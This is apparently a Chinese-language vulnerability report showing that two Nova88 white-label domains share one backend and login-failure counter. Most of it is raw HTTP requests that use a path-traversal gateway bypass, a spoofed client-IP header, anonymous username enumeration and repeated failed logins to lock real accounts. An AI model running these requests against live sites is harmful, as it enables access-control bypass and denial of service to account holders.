# Nova88 白标共享后端 / 租户隔离失败

## 结论
n13881388.com 与 www.nova88101.net 是同一部署的两个品牌入口，共享同一 membersite-bf.api 后端、
同一账号库与同一登录失败计数器。品牌隔离只存在于 vhost/cookie domain 层。

## 结构化复现（原始请求）

### 1. 白标入口穿透 BLOCKIP 网关 + 匿名枚举账号
```
POST /blockIp/%2e%2e/api/Site/ExistsUserName/1 HTTP/2
Host: www.n13881388.com
CF-Connecting-IP: 8.8.8.8
Content-Type: application/json

{"username":"admin"}
```
```
HTTP/2 200
{"data":true,"errorCode":0}
```

### 2. 品牌 A 记录一次失败计数
```
POST /blockIp/%2e%2e/api/Site/SignInV2 HTTP/2
Host: www.nova88101.net
CF-Connecting-IP: 8.8.8.8
Content-Type: application/json

{"userName":"kenneth","userpwd":"eA=="}
```
```
HTTP/2 200
{"errorCode":1104,"loginErrorCount":3}
```

### 3. 关键判据：换品牌后同一账号计数 3 → 4
```
POST /blockIp/%2e%2e/api/Site/SignInV2 HTTP/2
Host: www.n13881388.com
CF-Connecting-IP: 8.8.8.8
Content-Type: application/json

{"userName":"kenneth","userpwd":"eA=="}
```
```
HTTP/2 200
{"errorCode":1104,"loginErrorCount":4}
```

### 4. 锁定状态跨品牌共享
```
POST /blockIp/%2e%2e/api/Site/SignInV2 HTTP/2
Host: www.n13881388.com
CF-Connecting-IP: 8.8.8.8
Content-Type: application/json

{"userName":"webmaster","userpwd":"eA=="}
```
```
HTTP/2 200
{"errorCode":1102,"message":"Your account is locked"}
```
（webmaster 在本站已被锁定，换品牌后同样 1102）

### 5. 反证：siteId 参数不生效
```
POST /blockIp/%2e%2e/api/Promotion/GetPromotionList HTTP/2
Host: www.n13881388.com
CF-Connecting-IP: 8.8.8.8
Content-Type: application/json

{"langId":1,"currencyId":2,"deviceType":1,"siteId":99}
```
```
HTTP/2 200 26899B，data 与 siteId=1 完全一致，仅 traceId 变化
```

## 同部署指纹（等价判据）
- 首页：两站均 250643B，buildId=95Vjk3PPs7QOKvFNBrs6z
- window.__ENV：27 字段 0 差异
- 网关拦截页：/BLOCKIP/index.html MD5 520334f7 一致
- GetPromotionList：36 个 bonusCode 集合 MD5 c15d2dae 两站一致

## 影响
- 账号锁定 DoS 可从两个入口发起，联合计数更快触发，且锁定后换品牌无法自救
- 匿名用户枚举（ExistsUserName）在两个品牌上等价可用